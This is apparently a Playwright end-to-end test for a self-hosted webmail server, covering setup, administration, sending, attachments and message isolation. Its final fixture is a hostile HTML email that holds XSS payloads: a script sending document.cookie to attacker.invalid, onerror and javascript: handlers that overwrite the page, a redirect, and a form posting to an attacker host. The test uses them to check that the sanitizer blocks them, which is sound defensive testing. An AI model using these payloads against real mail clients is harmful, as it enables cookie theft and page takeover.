import { aiSettings, mailAssistant } from './ai.mjs';
import { serverTools, personalTools } from './workspace.mjs';
import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import path from 'node:path';
import { chromium, expect } from '@playwright/test';
import { domainless } from './onboarding.mjs';
import { standaloneWebmail } from './webmail.mjs';
import { verifySessionRaces } from './session.mjs';
import { verifyManagementAccess } from './management-access.mjs';
import { verifyAdministration } from './administration.mjs';

let input = '';
for await (const chunk of process.stdin) input += chunk;
const fixture = JSON.parse(input);
const port = Number(process.argv[2]);
assert(Number.isInteger(port) && port > 1024 && port <= 65535);
const base = `https://127.0.0.1:${port}`;
const artifacts = process.env.SOLIDMAILER_BROWSER_ARTIFACTS || path.resolve('test-results');
await fs.mkdir(artifacts, { recursive: true, mode: 0o700 });
const browser = await chromium.launch({
  args: ['--disable-dev-shm-usage', '--host-resolver-rules=MAP webmail.example.test 127.0.0.1'],
});
const context = await browser.newContext({
  ignoreHTTPSErrors: true,
  viewport: { width: 1440, height: 1000 },
  acceptDownloads: true,
});
const page = await context.newPage();
if (fixture.scenario === 'webmail') {
  try {
    await standaloneWebmail(browser, page, base, fixture, artifacts);
  } finally {
    await browser.close();
  }
  process.exit(0);
}
if (fixture.scenario === 'domainless') {
  try {
    await domainless(page, base, fixture, artifacts);
  } finally {
    await browser.close();
  }
  process.exit(0);
}
async function importMail(raw) {
  await page.evaluate(async (raw) => {
    const profile = sessionStorage.getItem('solidmailer:profile');
    const headers = profile ? { 'X-solidMailer-Profile': profile } : {};
    const owner = (await (await fetch('/api/me', { headers })).json()).id;
    const request = async (name, args) => {
      for (let attempt = 0; attempt < 3; attempt++) {
        const wire = await fetch('/jmap', {
          method: 'POST',
          headers: { ...headers, 'Content-Type': 'application/json' },
          body: JSON.stringify({
            using: ['urn:ietf:params:jmap:core', 'urn:ietf:params:jmap:mail'],
            methodCalls: [[name, { accountId: owner, ...args }, 'seed']],
          }),
        });
        const response = await wire.json();
        const result = response.methodResponses?.[0];
        const busyRead =
          name === 'Mailbox/get' &&
          (wire.status === 503 ||
            (result?.[0] === 'error' && result[1]?.type === 'serverUnavailable'));
        if (busyRead && attempt < 2) {
          await new Promise((resolve) => setTimeout(resolve, 250 * (attempt + 1)));
          continue;
        }
        if (!wire.ok || result?.[0] !== name)
          throw new Error(
            `Unable to prepare browser fixture ${name}: HTTP ${wire.status}, ${result?.[1]?.type || response.type || 'missing response'}`,
          );
        return result[1];
      }
    };
    const boxes = await request('Mailbox/get', {});
    const inbox = boxes.list.find((folder) => folder.role === 'inbox').id;
    const blob = await (
      await fetch(`/jmap/upload/${owner}`, {
        method: 'POST',
        headers: { ...headers, 'Content-Type': 'message/rfc822' },
        body: raw,
      })
    ).json();
    const result = await request('Email/import', {
      emails: { sample: { blobId: blob.blobId, mailboxIds: { [inbox]: true } } },
    });
    if (!result.created?.sample) throw new Error('Unable to import browser fixture');
  }, raw);
}
const errors = [];
const external = [];
const pendingJmap = new Set();
const jmapResults = [];
const downloadResults = [];
page.on('response', async (response) => {
  if (new URL(response.url()).pathname.startsWith('/jmap/download/')) {
    downloadResults.push({
      status: response.status(),
      length: response.headers()['content-length'],
    });
  }
  if (response.url() !== `${base}/jmap`) return;
  const result = {
    methods: response
      .request()
      .postDataJSON()
      ?.methodCalls?.map(([name]) => name),
    status: response.status(),
  };
  jmapResults.push(result);
  const body = await response.json().catch(() => undefined);
  result.errors = body?.methodResponses
    ?.filter(([name]) => name === 'error')
    .map(([, value]) => value.type);
});
page.on('request', (request) => {
  if (request.url() === `${base}/jmap` && request.method() === 'POST') pendingJmap.add(request);
});
page.on('requestfinished', (request) => pendingJmap.delete(request));
page.on('requestfailed', (request) => {
  pendingJmap.delete(request);
  if (new URL(request.url()).pathname.startsWith('/jmap/download/')) {
    downloadResults.push({ failure: request.failure()?.errorText });
  }
});
let holdMailboxReload = false;
let releaseMailboxReload;
let rejectedMailboxReloads = 0;
let recoveredMailboxReloads = 0;
let rejectedMethodReloads = 0;
let failSubmission = false;
let submissionAttempts = 0;
let rejectedDownloads = 0;
let delayOriginal = true;
const plainBody = 'A real message with an attachment. <b>literal markup</b>.';
page.on('pageerror', (error) => errors.push(error.message));
await page.route('**/*', (route) => {
  if (
    !route
      .request()
      .url()
      .startsWith(base + '/')
  ) {
    external.push(route.request().url());
    return route.abort();
  }
  if (route.request().url().startsWith(`${base}/jmap/download/`)) {
    if (rejectedDownloads > 0) {
      rejectedDownloads--;
      return route.fulfill({
        status: 503,
        contentType: 'application/problem+json',
        body: JSON.stringify({ type: 'serverUnavailable', status: 503 }),
      });
    }
    if (delayOriginal && new URL(route.request().url()).pathname.endsWith('/message.eml')) {
      delayOriginal = false;
      // The eventual blob download must still work after transient user
      // activation has expired, without weakening the browser's policies.
      return new Promise((resolve) => setTimeout(() => resolve(route.continue()), 6000));
    }
  }
  if (route.request().url() === `${base}/jmap` && route.request().method() === 'POST') {
    const calls = route.request().postDataJSON()?.methodCalls || [];
    if (calls.some(([name]) => name === 'EmailSubmission/set')) {
      submissionAttempts++;
      if (failSubmission) {
        failSubmission = false;
        return route.fulfill({
          status: 503,
          contentType: 'application/problem+json',
          body: JSON.stringify({ type: 'serverUnavailable', status: 503 }),
        });
      }
    }
    if (calls.some(([name]) => name === 'Mailbox/query')) {
      if (holdMailboxReload) {
        holdMailboxReload = false;
        return new Promise((resolve) => {
          releaseMailboxReload = () => {
            rejectedMailboxReloads++;
            releaseMailboxReload = undefined;
            resolve(
              route.fulfill({
                status: 503,
                contentType: 'application/problem+json',
                headers: { 'Retry-After': '1' },
                body: JSON.stringify({ type: 'serverUnavailable', status: 503 }),
              }),
            );
          };
        });
      }
      if (rejectedMailboxReloads && !rejectedMethodReloads) {
        rejectedMethodReloads++;
        return route.fulfill({
          status: 200,
          contentType: 'application/json',
          body: JSON.stringify({
            sessionState: 'busy-fixture',
            methodResponses: calls.map(([, , id]) => ['error', { type: 'serverUnavailable' }, id]),
          }),
        });
      }
      if (rejectedMethodReloads) recoveredMailboxReloads++;
    }
  }
  return route.continue();
});
try {
  await page.goto(base + '/setup');
  await expect(page.getByRole('heading', { name: 'Name your server' })).toBeVisible();
  await page.getByLabel(/^Setup token/).fill(fixture.token);
  await page.getByLabel(/^Server hostname/).fill('mail.example.test');
  await page.getByLabel(/^Server time zone/).selectOption('UTC');
  await page.getByRole('button', { name: 'Continue', exact: true }).click();
  await page.getByLabel('Display name (optional)', { exact: true }).fill('Browser Administrator');
  await page.getByLabel(/^Administrator username/).fill('operator');
  await page.getByLabel(/^Password/).fill(fixture.operatorPassword);
  await page.getByLabel('Confirm password', { exact: true }).fill(fixture.operatorPassword);
  await page.getByRole('button', { name: 'Continue', exact: true }).click();
  await page.getByText('Encrypted backups', { exact: true }).click();
  await expect(page.getByLabel('Schedule', { exact: true })).toHaveValue('daily');
  await expect(page.getByLabel('Copies to keep')).toHaveValue('7');
  await page.getByLabel('TLS certificates', { exact: true }).selectOption('manual');
  await expect(page.getByLabel('Certificate contact email')).toHaveCount(0);
  await page.getByRole('button', { name: 'Continue', exact: true }).click();
  await page.getByLabel('Add a mail domain now').check();
  await page.getByLabel(/^Mail domain/).fill('example.test');
  await page.getByLabel('Create the first mailbox').check();
  await page.getByLabel(/^Mailbox address/).fill('admin');
  await page.getByLabel(/^Mailbox display name/).fill('Browser Administrator');
  await page.getByLabel(/^Mailbox password/).fill(fixture.adminPassword);
  await page.getByRole('button', { name: 'Create my server', exact: true }).click();
  await expect(page.getByRole('heading', { name: 'Setup checklist' })).toBeVisible({
    timeout: 30000,
  });
  await expect(page).toHaveURL(base + '/admin/#admin/overview');
  assert.equal(await page.evaluate(async () => (await fetch('/api/me')).status), 401);
  await page.screenshot({ path: path.join(artifacts, 'setup-overview.png'), fullPage: true });
  const cookies = await context.cookies();
  assert(
    cookies.some((cookie) => cookie.httpOnly && cookie.secure && cookie.sameSite === 'Strict'),
  );
  assert.equal(await page.evaluate(() => document.cookie), '');
  await page.getByRole('link', { name: 'Admin', exact: true }).click();
  await page.getByRole('link', { name: 'ClamAV', exact: true }).click();
  await expect(page.getByRole('heading', { name: 'ClamAV' })).toBeVisible();
  await expect(page.getByLabel('Incoming mail', { exact: true })).not.toBeChecked();
  await page.getByText('Attachment rules', { exact: true }).click();
  await expect(page.getByLabel('Block risky file types')).toBeChecked();
  await page.getByRole('button', { name: 'Save policy' }).click();
  await expect(page.getByText('Antivirus settings saved.')).toBeVisible();
  await page.screenshot({ path: path.join(artifacts, 'antivirus.png'), fullPage: true });
  await page.getByRole('link', { name: 'Mailboxes', exact: true }).click();
  await page.getByRole('button', { name: 'Create account', exact: true }).click();
  const account = page.getByRole('dialog', { name: 'Create account', exact: true });
  await account.getByLabel('Email address', { exact: true }).fill('bob@example.test');
  await account.getByLabel('Display name', { exact: true }).fill('Bob Browser');
  await account.getByLabel(/^Initial password/).fill(fixture.userPassword);
  await account.getByRole('button', { name: 'Save', exact: true }).click();
  await expect(account).not.toBeVisible({ timeout: 30000 });
  await expect(page.getByText('bob@example.test', { exact: true })).toBeVisible();
  await page.getByRole('link', { name: 'Shared mailboxes', exact: true }).click();
  await page.getByRole('button', { name: 'Share mailbox' }).click();
  await page.getByLabel('Mailbox address').fill('bob@example.test');
  await page.getByRole('button', { name: 'Enable sharing' }).click();
  await page.getByRole('button', { name: 'Add member' }).click();
  await page.getByLabel('Member email').fill('admin@example.test');
  await page.getByRole('dialog').getByRole('button', { name: 'Save', exact: true }).click();
  await expect(page.getByRole('button', { name: 'Edit', exact: true })).toBeVisible();
  await page.screenshot({ path: path.join(artifacts, 'shared-mail.png') });
  await page.getByRole('link', { name: 'Routing', exact: true }).click();
  await page.getByRole('button', { name: 'Set limit' }).click();
  await page.getByLabel('Recipient domain').fill('example.org');
  await page.getByRole('dialog').getByRole('button', { name: 'Save', exact: true }).click();
  await expect(page.getByText('example.org', { exact: true })).toBeVisible();
  await page.screenshot({ path: path.join(artifacts, 'outbound.png') });
  await page.getByRole('link', { name: 'Recovery', exact: true }).click();
  await page.getByRole('button', { name: 'Retention settings' }).click();
  await expect(page.getByLabel('Trash · days')).toHaveValue('30');
  await page.getByRole('button', { name: 'Close dialog' }).click();
  await page.getByRole('link', { name: 'Aliases', exact: true }).click();
  await page.getByRole('button', { name: 'Add alias', exact: true }).click();
  const alias = page.getByRole('dialog', { name: 'Add alias', exact: true });
  await alias.getByLabel('Alias address', { exact: true }).fill('team@example.test');
  await alias.getByLabel('Deliver to', { exact: true }).selectOption({ label: 'bob@example.test' });
  await alias.getByRole('button', { name: 'Save', exact: true }).click();
  await expect(alias).not.toBeVisible();
  await expect(page.getByText('team@example.test', { exact: true })).toBeVisible();
  await page.getByRole('link', { name: 'Domains', exact: true }).click();
  await page.getByRole('button', { name: 'View DNS records' }).click();
  const records = page.getByRole('dialog', { name: 'DNS for example.test', exact: true });
  await expect(records.getByText('sm1._domainkey.example.test', { exact: true })).toBeVisible();
  await expect(records.locator('pre').filter({ hasText: 'v=DKIM1; k=rsa; p=' })).toBeVisible();
  await records.getByRole('button', { name: 'Close dialog', exact: true }).click();
  await page.getByRole('button', { name: 'Automation', exact: true }).click();
  await expect(page.getByLabel('Automatic certificates')).toHaveValue('off');
  await page.getByRole('button', { name: 'Close dialog' }).click();
  await page.keyboard.press('Control+k');
  await page.getByLabel('Find pages or domains').fill('Protection overview');
  await page
    .getByRole('dialog')
    .getByRole('link', { name: /Protection overview/ })
    .click();
  await expect(page.getByRole('heading', { name: 'Scanner health' })).toBeVisible();
  await page.screenshot({ path: path.join(artifacts, 'protection.png') });
  await page.getByRole('button', { name: 'Switch domain' }).click();
  await page
    .getByRole('dialog')
    .getByRole('button', { name: /example.test/ })
    .click();
  await page.getByRole('link', { name: 'Policies', exact: true }).first().click();
  await page.getByRole('button', { name: 'Strict', exact: true }).click();
  await page.getByRole('button', { name: 'Save override' }).click();
  await expect(page.getByText('Protection policy saved.')).toBeVisible();
  await expect(page.getByText(/Domain · 4 .* 8 .* 15/)).toBeVisible();
  await page.getByRole('button', { name: 'Switch domain' }).click();
  await page
    .getByRole('dialog')
    .getByRole('button', { name: /All domains/ })
    .click();
  await serverTools(page, artifacts);
  await aiSettings(page, artifacts);
  await page.getByRole('button', { name: 'Sign out', exact: true }).click();
  await expect(page.getByLabel('Username or delegated email')).toBeVisible();
  await page.goto(base);
  await page.getByLabel('Email address', { exact: true }).fill('admin@example.test');
  await page.getByLabel('Password', { exact: true }).fill(fixture.adminPassword);
  {
    const signedIn = page.waitForResponse(
      (r) => new URL(r.url()).pathname === '/api/login' && r.request().method() === 'POST',
      { timeout: 30000 },
    );
    await page.getByRole('button', { name: 'Sign in', exact: true }).click();
    assert.equal((await signedIn).status(), 200);
  }
  await expect(page.getByRole('heading', { name: 'Inbox', exact: true })).toBeVisible();
  const chooser = page.getByRole('button', { name: 'Switch mailbox', exact: true });
  await chooser.click();
  await page
    .getByRole('dialog')
    .getByRole('button', { name: /bob@example.test/ })
    .click();
  await expect(page.getByRole('button', { name: 'New message', exact: true })).toBeDisabled();
  await chooser.click();
  await page
    .getByRole('dialog')
    .getByRole('button', { name: /^admin@example.test/ })
    .click();
  await expect(page.getByRole('button', { name: 'New message', exact: true })).toBeEnabled();
  await importMail(
    'From: inbox@remote.example\r\nTo: admin@example.test\r\nSubject: Unified inbox probe\r\n\r\nTest\r\n',
  );
  await personalTools(page, fixture, artifacts);
  await page.getByRole('button', { name: 'New message', exact: true }).click();
  let compose = page.getByRole('dialog', { name: 'New message', exact: true });
  await compose.getByLabel('To', { exact: true }).fill('team@example.test');
  await compose.getByLabel('Subject', { exact: true }).fill('Hello from the browser');
  await compose.getByLabel('Message', { exact: true }).fill(plainBody);
  await compose.locator('input[type=file]').setInputFiles({
    name: 'tiny.bin',
    mimeType: 'application/octet-stream',
    buffer: Buffer.from([0, 1, 2, 255]),
  });
  await expect(compose.getByText('tiny.bin', { exact: true })).toBeVisible();
  await compose.getByRole('button', { name: 'Save draft', exact: true }).click();
  await expect(compose).not.toBeVisible();
  await page
    .getByRole('navigation', { name: 'Mail folders', exact: true })
    .getByRole('button', { name: /^Drafts/ })
    .click();
  await page.getByRole('button', { name: /Hello from the browser/ }).click();
  await expect(page.getByRole('button', { name: 'Edit draft', exact: true })).toBeVisible();
  holdMailboxReload = true;
  await page.getByRole('button', { name: 'Refresh mail', exact: true }).click();
  await expect.poll(() => Boolean(releaseMailboxReload)).toBe(true);
  await page.evaluate(
    () => new Promise((resolve) => requestAnimationFrame(() => requestAnimationFrame(resolve))),
  );
  assert.equal(
    await page.getByRole('button', { name: /^Drafts/ }).count(),
    1,
    'refresh discarded the loaded folder list',
  );
  assert.equal(
    await page.getByRole('button', { name: 'Edit draft', exact: true }).count(),
    1,
    'refresh unmounted the selected message',
  );
  releaseMailboxReload();
  await expect.poll(() => rejectedMailboxReloads).toBe(1);
  await expect.poll(() => rejectedMethodReloads).toBe(1);
  await expect.poll(() => recoveredMailboxReloads).toBeGreaterThan(0);
  await expect(
    page.getByText('The server is busy. Please try again shortly.', { exact: true }),
  ).not.toBeVisible();
  await page.getByRole('button', { name: 'Edit draft', exact: true }).click();
  compose = page.getByRole('dialog', { name: 'New message', exact: true });
  await expect(compose.getByLabel('Message', { exact: true })).toHaveValue(plainBody);
  failSubmission = true;
  await compose.getByRole('button', { name: 'Send message', exact: true }).click();
  await expect(
    compose.getByRole('alert').filter({ hasText: 'The server is busy. Please try again shortly.' }),
  ).toBeVisible();
  assert.equal(submissionAttempts, 1, 'a failed send was automatically retried');
  await compose.getByRole('button', { name: 'Send message', exact: true }).click();
  await expect(compose).not.toBeVisible({ timeout: 30000 });
  assert.equal(submissionAttempts, 2, 'the explicit send retry was lost');
  await expect(
    page.getByRole('status').filter({ hasText: 'Message submitted for delivery.' }),
  ).toBeVisible();
  await page.getByRole('link', { name: 'Account settings', exact: true }).click();
  await expect(page.getByRole('heading', { name: 'AI privacy' })).toBeVisible();
  await expect.poll(() => pendingJmap.size).toBe(0);
  await importMail(
    'From: Alex <alex@remote.example>\r\nReply-To: team@remote.example\r\nTo: admin@example.test\r\nSubject: Meeting notes\r\n\r\nPlease confirm our meeting.\r\n',
  );
  await page.getByRole('link', { name: 'Mail', exact: true }).click();
  await page.getByRole('button', { name: /Meeting notes/ }).click();
  await mailAssistant(page, artifacts);
  assert.equal(submissionAttempts, 2);
  await page.getByRole('button', { name: 'Sign out', exact: true }).click();
  await expect(page.getByRole('heading', { name: 'Welcome back', exact: true })).toBeVisible();
  await page.getByLabel('Email address', { exact: true }).fill('bob@example.test');
  await page.getByLabel('Password', { exact: true }).fill(fixture.userPassword);
  {
    const signedIn = page.waitForResponse(
      (r) => new URL(r.url()).pathname === '/api/login' && r.request().method() === 'POST',
      { timeout: 30000 },
    );
    await page.getByRole('button', { name: 'Sign in', exact: true }).click();
    assert.equal((await signedIn).status(), 200);
  }
  await page.getByRole('button', { name: /Hello from the browser/ }).click();
  await expect(
    page.getByRole('heading', { name: 'Hello from the browser', exact: true }),
  ).toBeVisible();
  await expect(page.locator('article.reader .plain-message')).toHaveText(plainBody);
  // Bob's mailbox is shared, so the assistant stays unavailable even to the owner.
  await expect(page.getByLabel('AI assistant', { exact: true })).toHaveCount(0);
  await expect(page.locator('article.reader iframe')).toHaveCount(0);
  await expect(page.getByRole('link', { name: 'Admin', exact: true })).toHaveCount(0);
  assert.equal(await page.evaluate(async () => (await fetch('/api/admin/users')).status), 403);
  const downloadEvent = page.waitForEvent('download');
  await page.getByRole('link', { name: /tiny.bin/ }).click();
  const downloaded = await downloadEvent;
  const downloadedPath = path.join(artifacts, 'tiny.bin');
  try {
    await downloaded.saveAs(downloadedPath);
  } catch (error) {
    const probe = await context.request.get(downloaded.url()).catch(() => undefined);
    downloadResults.push({
      downloadFailure: await downloaded.failure(),
      probeStatus: probe?.status(),
      probeLength: probe ? (await probe.body()).length : undefined,
    });
    throw error;
  }
  assert.deepEqual(await fs.readFile(downloadedPath), Buffer.from([0, 1, 2, 255]));
  const attachment = page.locator('.download-control').filter({ hasText: 'tiny.bin' });
  const attachmentError = attachment.getByRole('alert');
  let extraDownloads = 0;
  const counted = () => extraDownloads++;
  page.on('download', counted);
  rejectedDownloads = 3;
  await attachment.getByRole('link').click();
  await expect(attachmentError).toHaveText('The server is busy. Please try again shortly.');
  assert.equal(rejectedDownloads, 0);
  assert.equal(extraDownloads, 0, 'an error response was saved as an attachment');
  const retryDownload = page.waitForEvent('download');
  await attachment.getByRole('link').click();
  const retryFile = await retryDownload;
  const retryPath = path.join(artifacts, 'tiny-retry.bin');
  await retryFile.saveAs(retryPath);
  assert.deepEqual(await fs.readFile(retryPath), Buffer.from([0, 1, 2, 255]));
  await expect(attachmentError).not.toBeVisible();
  page.off('download', counted);
  const originalDownload = page.waitForEvent('download');
  await page.getByRole('link', { name: 'Download original', exact: true }).click();
  await expect(
    page.getByRole('status', { name: '' }).filter({ hasText: 'Preparing download' }),
  ).toBeVisible();
  const original = await originalDownload;
  assert.equal(original.suggestedFilename(), 'message.eml');
  const originalPath = path.join(artifacts, 'message.eml');
  await original.saveAs(originalPath);
  assert.match(
    (await fs.readFile(originalPath)).toString(),
    /^subject:\s*Hello from the browser\r?$/im,
  );
  assert.equal(external.length, 0, 'Unexpected external network request');
  // Fixture imports bypass the UI's bounded request queue. Leave the mail
  // view and finish its reads before preparing another message, so seeding
  // cannot race the reader and folder refresh for JSON admission.
  await page.getByRole('link', { name: 'Account settings', exact: true }).click();
  await expect(
    page.getByRole('heading', { name: 'Make yourself at home.', exact: true }),
  ).toBeVisible();
  await expect(page.getByRole('heading', { name: 'Connect your device' })).toBeVisible();
  await expect(page.getByRole('link', { name: 'Download Apple Mail profile' })).toBeVisible();
  // Identity/get sorts opaque IDs derived from the random account UUID.
  // Readiness requires the exact addresses, independently of their order.
  await expect
    .poll(async () =>
      (await page.locator('.identity-settings summary strong').allTextContents()).sort(),
    )
    .toEqual(['bob@example.test', 'team@example.test']);
  await expect.poll(() => pendingJmap.size).toBe(0);
  const raw =
    'From: Attacker <attacker@remote.example>\r\nTo: bob@example.test\r\nSubject: An untrusted HTML message\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=browser-mail\r\n\r\n' +
    '--browser-mail\r\nContent-Type: text/plain; charset=utf-8\r\n\r\n<b>literal header</b>\r\n' +
    '--browser-mail\r\nContent-Type: text/html; charset=utf-8\r\n\r\n' +
    '<meta http-equiv="refresh" content="0;url=https://attacker.invalid/redirect">' +
    '<style>@import url("https://attacker.invalid/style"); body{background-image:url("https://tracking.invalid/background")}</style>' +
    '<h2>A message, safely contained.</h2><p>The readable content should survive.</p>' +
    '<script>fetch("https://attacker.invalid/script?cookie="+document.cookie)</script>' +
    '<img alt="Tracking image" src="https://tracking.invalid/pixel" onerror="parent.document.body.innerHTML=\'owned\'">' +
    '<a href="javascript:parent.document.body.innerHTML=\'owned\'">Unsafe link</a>' +
    '<iframe src="https://attacker.invalid/frame"></iframe>' +
    '<form action="https://attacker.invalid/form"><input value="secret"><button>Submit</button></form>\r\n' +
    '--browser-mail\r\nContent-Type: text/plain; charset=utf-8\r\n\r\n<img src="https://attacker.invalid/plain">\r\n--browser-mail--\r\n';
  await importMail(raw);
  await page.getByRole('link', { name: 'Mail', exact: true }).click();
  await page.getByRole('button', { name: /An untrusted HTML message/ }).click();
  const frame = page.frameLocator('iframe[title="Message content"]');
  await expect(
    frame.getByRole('heading', { name: 'A message, safely contained.', exact: true }),
  ).toBeVisible();
  await expect(frame.getByText('<b>literal header</b>', { exact: true })).toBeVisible();
  await expect(
    frame.getByText('<img src="https://attacker.invalid/plain">', { exact: true }),
  ).toBeVisible();
  await expect(frame.locator('script,form,input,button,iframe,object,embed')).toHaveCount(0);
  await expect(frame.getByText('Unsafe link', { exact: true })).not.toHaveAttribute('href');
  await expect(frame.getByAltText('Tracking image', { exact: true })).not.toHaveAttribute('src');
  assert.equal(
    await frame.locator('body').evaluate(() => {
      try {
        void parent.document.body;
        return false;
      } catch {
        return true;
      }
    }),
    true,
  );
  assert.equal(external.length, 0, 'Tracking content escaped the default message policy');
  await page.screenshot({ path: path.join(artifacts, 'mail-desktop.png'), fullPage: true });
  await page.getByRole('button', { name: 'Load external images', exact: true }).click();
  await expect
    .poll(() => external.some((url) => url === 'https://tracking.invalid/pixel'))
    .toBe(true);
  assert.equal(
    external.some((url) => /attacker\.invalid\/(script|redirect|frame|form|plain)/.test(url)),
    false,
  );
  await page.getByRole('button', { name: 'Block images', exact: true }).click();
  await page.setViewportSize({ width: 390, height: 844 });
  await page.screenshot({ path: path.join(artifacts, 'mail-mobile.png'), fullPage: true });
  assert.equal(
    await page.evaluate(
      () => document.documentElement.scrollWidth <= document.documentElement.clientWidth,
    ),
    true,
  );
  await page.getByRole('button', { name: 'Back to messages', exact: true }).click();
  await expect(page.getByRole('heading', { name: 'Inbox', exact: true })).toBeVisible();
  assert.equal(errors.length, 0, errors.join('\n'));
  await verifySessionRaces(browser, base, fixture, artifacts);
  await verifyAdministration(browser, base, fixture, artifacts);
  await verifyManagementAccess(browser, base, fixture, artifacts);
  console.log(
    'Browser setup, administration, draft, delivery, attachment, isolation, hostile HTML, tracking and mobile checks passed.',
  );
} catch (error) {
  console.error('Download results:', downloadResults);
  console.error('Recent JMAP results:', jmapResults.slice(-20));
  console.error(
    'Outstanding JMAP methods:',
    [...pendingJmap].map((request) => request.postDataJSON()?.methodCalls?.map(([name]) => name)),
  );
  releaseMailboxReload?.();
  await page
    .screenshot({ path: path.join(artifacts, 'failure.png'), fullPage: true })
    .catch(() => undefined);
  throw error;
} finally {
  await context.close();
  await browser.close();
}
